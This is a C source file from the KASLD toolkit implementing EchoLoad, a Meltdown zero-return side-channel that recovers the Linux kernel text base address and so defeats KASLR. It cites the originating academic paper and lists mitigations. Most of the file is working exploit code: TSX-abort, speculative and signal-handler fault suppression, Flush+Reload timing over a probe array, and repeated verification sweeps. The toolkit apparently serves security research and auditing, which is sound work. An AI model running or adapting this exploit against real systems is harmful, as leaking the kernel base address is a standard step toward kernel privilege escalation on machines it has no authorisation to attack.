// This file is part of KASLD - https://github.com/bcoles/kasld
//
// EchoLoad side-channel KASLR bypass.
//
// Exploits the fact that on Meltdown-vulnerable Intel CPUs, a faulting
// load to a kernel address returns zero (rather than stalling) when the
// permission check fails. Encoding that zero into a Flush+Reload
// probe array distinguishes mapped kernel pages from unmapped ones:
// mapped pages return zero (cache hit on probe[0]); unmapped pages stall
// and produce no cache fill.
//
// Three transient execution modes are supported (compile-time selection):
//   - TSX abort:     Most reliable. Requires CPUID RTM bit (Intel TSX).
//   - Speculation:   Uses misspeculation via ret-to-call gadget. Works
//                    without TSX but slower and noisier, especially in VMs.
//   - Signal handler: Uses SIGSEGV + setjmp/longjmp. Fallback.
//
// The attack probes the 1 GiB kernel text window in 2 MiB steps. On
// vulnerable hardware with KPTI enabled, the lowest confirmed address is
// typically __entry_text_start; with KPTI disabled, it is _stext.
//
// On non-vulnerable hardware (AMD CPUs, modern Intel with in-silicon
// Meltdown fix), the transient load stalls rather than returning zero,
// so no cache line is filled and no result is produced. The component
// exits cleanly with no output — no false positives.
//
// Technique by Claudio Canella, Michael Schwarz, Martin Haubenwallner,
// Martin Schwarzl, and Daniel Gruss:
// "KASLR: Break It, Fix It, Repeat" (Asia CCS 2020)
//
// Leak primitive:
//   Data leaked:      kernel text virtual base address
//   Kernel subsystem: arch/x86 — Meltdown zero-return transient execution
//   Data structure:   kernel text mapping (faulting load returns zero)
//   Address type:     virtual (kernel text)
//   Method:           timing (Flush+Reload on probe array)
//   Status:           unfixed on Meltdown-vulnerable hardware
//   Access check:     N/A (hardware side-channel — no kernel gate)
//   Source:           N/A (hardware side-channel)
//
// Mitigations:
//   Non-Meltdown hardware (all AMD CPUs, Intel Ice Lake+) is immune —
//   the transient load stalls instead of returning zero. TSX disabled
//   (microcode or CONFIG_X86_INTEL_TSX_MODE_OFF) blocks the most
//   reliable mode but signal-handler mode still works. KPTI does not
//   fully mitigate (zero-return still distinguishes mapped vs unmapped).
//
// References:
// https://cc0x1f.net/publications/kaslr.pdf
// https://github.com/cc0x1f/store-to-leak-forwarding-there-and-back-again
// https://i.blackhat.com/asia-20/Friday/asia-20-Canella-Store-To-Leak-Forwarding-There-And-Back-Again-wp.pdf
//
// The store-to-leak reference code (cc0x1f) is used with the authors'
// permission.
//
// Debugging:
//   -v / KASLD_VERBOSE      the posture and the recovered base.
//   KASLD_ECHOLOAD_DEBUG=1  the hit count of every slot that scored at all,
//                           with the threshold marked -- the threshold is the
//                           whole decision, so a winner one count clear of its
//                           neighbours reads very differently from one that
//                           towered over them.
//
// KASLD_BUILD_NO_OPTIMIZE: built -O0 (Makefile) so the optimizer cannot reorder
// or elide the timing / cache-probe / speculation measurements this technique
// relies on; a per-function no-opt attribute is not a reliable substitute.
// ---
// <bcoles@gmail.com>

#if !defined(__x86_64__) && !defined(__amd64__)
#error "Architecture is not supported"
#endif

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include "include/sidechannel.h"
#include <memory.h>
#include <setjmp.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>

/* =========================================================================
 * Configuration
 * =========================================================================
 */

/* Transient execution mode (select exactly one).
 *
 * TSX abort mode is the default. Falls back to signal handler mode if
 * the CPU lacks RTM support, so it is safe to leave TSX enabled.
 */
#define ECHOLOAD_USE_TSX 1
#define ECHOLOAD_USE_SPECULATION 0
#define ECHOLOAD_USE_SIGNAL 0

/* Number of interleaved iterations over the full scan window. Each
 * address is probed once per iteration, and cache hits are accumulated.
 *
 * Uses the same statistical approach as entrybleed: many interleaved
 * iterations to smooth noise, followed by unanimity verification.
 * Flush+Reload is self-resetting (clflush at the end of each probe),
 * so repeated iterations do not accumulate cache state. */
#define ECHOLOAD_ITERATIONS 100
#define ECHOLOAD_WARMUP 5

/* Minimum number of cache hits (out of ECHOLOAD_ITERATIONS) for an
 * address to be considered mapped. On Meltdown-vulnerable CPUs, mapped
 * kernel pages typically produce hit rates of 80-100%; noise on
 * non-vulnerable CPUs produces <5%. */
#define ECHOLOAD_HIT_THRESHOLD 50

/* Number of verification sweeps. The initial sweep result must match
 * all verification sweeps exactly (entrybleed-style unanimity check). */
#define ECHOLOAD_VERIFY 3

/* Scan window: uses api.h defines (VIRT_TEXT_PLAUSIBLE_MIN,
 * VIRT_TEXT_PLAUSIBLE_MAX). */
#define SCAN_STEP (KASLR_VIRT_ALIGN)
#define SCAN_SLOTS                                                             \
  ((unsigned long)(VIRT_TEXT_PLAUSIBLE_MAX - VIRT_TEXT_PLAUSIBLE_MIN) /        \
   SCAN_STEP)

KASLD_EXPLAIN("EchoLoad exploits the Meltdown vulnerability's zero-return "
              "behavior: on affected Intel CPUs, a speculative kernel memory "
              "read that faults returns zero to the transient execution path, "
              "but only for mapped pages. By using Flush+Reload to detect "
              "whether the speculative load produced a zero byte, the attack "
              "distinguishes mapped from unmapped kernel pages, revealing the "
              "KASLR text base. Requires Meltdown-vulnerable hardware (pre-Ice "
              "Lake Intel).");

KASLD_META("method:timing\n"
           "phase:probing\n"
           "discloses:virtual\n"
           "source:live\n"
           "status:experimental\n"
           "hardware:Meltdown-vulnerable CPU required\n");

/* =========================================================================
 * Fault suppression
 * =========================================================================
 */

/* --- Signal-based (SIGSEGV + longjmp) --- */
static jmp_buf trycatch_buf;

static int debug_mode; /* KASLD_ECHOLOAD_DEBUG: the hit count of every slot */

static void segfault_handler(int signum) {
  (void)signum;
  sigset_t sigs;
  sigemptyset(&sigs);
  sigaddset(&sigs, SIGSEGV);
  sigprocmask(SIG_UNBLOCK, &sigs, NULL);
  longjmp(trycatch_buf, 1);
}

/* --- Speculation (ret-to-call mispredict) --- */
#if ECHOLOAD_USE_SPECULATION
#define speculation_start(label) __asm__ goto("call %l0" : : : : label##_retp)
#define speculation_end(label)                                                 \
  __asm__ goto("jmp %l0" : : : : label);                                       \
  label##_retp : __asm__ goto("lea %l0(%%rip), %%rax\n\tmovq %%rax, "          \
                              "(%%rsp)\n\tret" : : : "rax" : label);           \
  label:                                                                       \
  __asm__ volatile("nop")
#endif

/* =========================================================================
 * EchoLoad single sweep
 * =========================================================================
 *
 * Scans [VIRT_TEXT_PLAUSIBLE_MIN, VIRT_TEXT_PLAUSIBLE_MAX) and returns the
 * lowest confirmed mapped address, or 0 if nothing was found.
 *
 * Uses interleaved iteration: visit every candidate address once per
 * iteration, repeat ECHOLOAD_ITERATIONS times, and accumulate per-slot
 * hit counts. This avoids branch predictor training from repeated
 * sequential probes at the same address.
 */
static unsigned long echoload_sweep(int use_tsx) {
  int hits[SCAN_SLOTS];
  memset(hits, 0, sizeof(hits));

  for (int iter = 0; iter < ECHOLOAD_ITERATIONS + ECHOLOAD_WARMUP; iter++) {
    volatile char *buffer = (volatile char *)VIRT_TEXT_PLAUSIBLE_MIN;

    for (unsigned long slot = 0; slot < SCAN_SLOTS; slot++) {
      flush(probe);

      if (use_tsx) {
        /* TSX abort mode */
        if (xbegin_wrapper() == ~0u) {
          maccess(0);
          maccess(probe + *(volatile char *)buffer);
          xend_wrapper();
        }
      }
#if ECHOLOAD_USE_SPECULATION
      else {
        /* Speculation mode */
        speculation_start(s);
        {
          maccess(0);
          maccess(probe + *(volatile char *)buffer);
        }
        speculation_end(s);
      }
#else
      else {
        /* Signal handler mode */
        if (!setjmp(trycatch_buf)) {
          maccess(0);
          maccess(probe + *(volatile char *)buffer);
        }
      }
#endif

      if (iter >= ECHOLOAD_WARMUP && flush_reload(probe))
        hits[slot]++;

      buffer += SCAN_STEP;
    }
  }

  /* Every slot's count, not only those that cleared the bar. The threshold is
   * the whole decision here, so what matters on unfamiliar hardware is whether
   * the winner towered over its neighbours or sat one count above them. */
  if (debug_mode) {
    kasld_info("# echoload: hits per slot (threshold %d of %d iterations)",
               ECHOLOAD_HIT_THRESHOLD, ECHOLOAD_ITERATIONS);
    for (unsigned long slot = 0; slot < SCAN_SLOTS; slot++)
      if (hits[slot])
        kasld_info("#   0x%lx %d%s", VIRT_TEXT_PLAUSIBLE_MIN + slot * SCAN_STEP,
                   hits[slot],
                   hits[slot] >= ECHOLOAD_HIT_THRESHOLD ? "  <- over threshold"
                                                        : "");
  }

  /* Return the lowest address above the hit threshold */
  for (unsigned long slot = 0; slot < SCAN_SLOTS; slot++) {
    if (hits[slot] >= ECHOLOAD_HIT_THRESHOLD)
      return VIRT_TEXT_PLAUSIBLE_MIN + slot * SCAN_STEP;
  }
  return 0;
}

/* =========================================================================
 * main
 * =========================================================================
 */
int main(void) {
  if (kasld_skip_live_probe("echoload"))
    return 0;

  debug_mode = kasld_env_enabled("KASLD_ECHOLOAD_DEBUG");
  int gated = kasld_skip_experimental("echoload");
  if (gated)
    return gated;

  kasld_info("trying the echoload store-forwarding side-channel ...");
  if (!is_intel_cpu()) {
    kasld_err("echoload: not an Intel CPU; attack not applicable");
    return kasld_disp_absent("not an Intel CPU");
  }

  int use_tsx;

/* Named once rather than at each report: the levelled logger is a macro, and a
 * preprocessor directive inside a macro's arguments is not portable. */
#if ECHOLOAD_USE_SPECULATION
  const char *fallback_mode = "speculation";
#else
  const char *fallback_mode = "signal handler";
#endif

#if ECHOLOAD_USE_TSX
  use_tsx = has_rtm();
  if (use_tsx)
    kasld_info("echoload: using TSX abort mode");
  else
    kasld_info("echoload: TSX not available, falling back to %s mode",
               fallback_mode);
#else
  use_tsx = 0;
  kasld_info("echoload: using %s mode", fallback_mode);
#endif

  if (!use_tsx) {
    signal(SIGSEGV, segfault_handler);
  }

  memset(probe, 1, sizeof(probe));

  cache_miss_threshold = detect_flush_reload_threshold();
  kasld_info("echoload: cache miss threshold: %zu cycles",
             cache_miss_threshold);

  /* Pin to a single core to reduce noise */
  pin_cpu_current();

  unsigned long addr = echoload_sweep(use_tsx);

  if (!addr) {
    kasld_err("echoload: no kernel mapping detected "
              "(CPU may not be vulnerable)");
    return kasld_disp_inconclusive(
        "no kernel mapping (CPU may not be vulnerable)");
  }

  /* Unanimity verification: repeat the full sweep and require every result to
   * match. If any sweep disagrees, the result is rejected entirely. */
  for (int v = 0; v < ECHOLOAD_VERIFY; v++) {
    if (addr != echoload_sweep(use_tsx)) {
      kasld_err("echoload: inconsistent results. Aborting ...");
      return kasld_disp_inconclusive(
          "inconsistent results (noise); a quieter run may resolve");
    }
  }

  /* The leaked address is the start of the kernel entry trampoline if
   * KPTI is active (__entry_text_start, the cpu_entry_area trampoline)
   * or _stext otherwise — both are well-known kernel text symbols. Which one
   * this is follows from the KPTI state, so where that is unestablished the
   * address is emitted unnamed: the measurement is sound either way, and a
   * symbol guessed from a state nothing established would name the wrong
   * landmark half the time. */
  const char *symbol = NULL;
  switch (detect_kpti_state()) {
  case KPTI_ON:
    symbol = "__entry_text_start";
    break;
  case KPTI_OFF:
    symbol = "_stext";
    break;
  case KPTI_UNKNOWN:
    kasld_err("KPTI state not established: reporting the address without a "
              "symbol, since KPTI decides which landmark it is");
    break;
  }

  kasld_found("echoload: %s = 0x%016lx", symbol ? symbol : "kernel text", addr);
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addr, symbol,
                      CONF_TIMING);

  return 0;
}
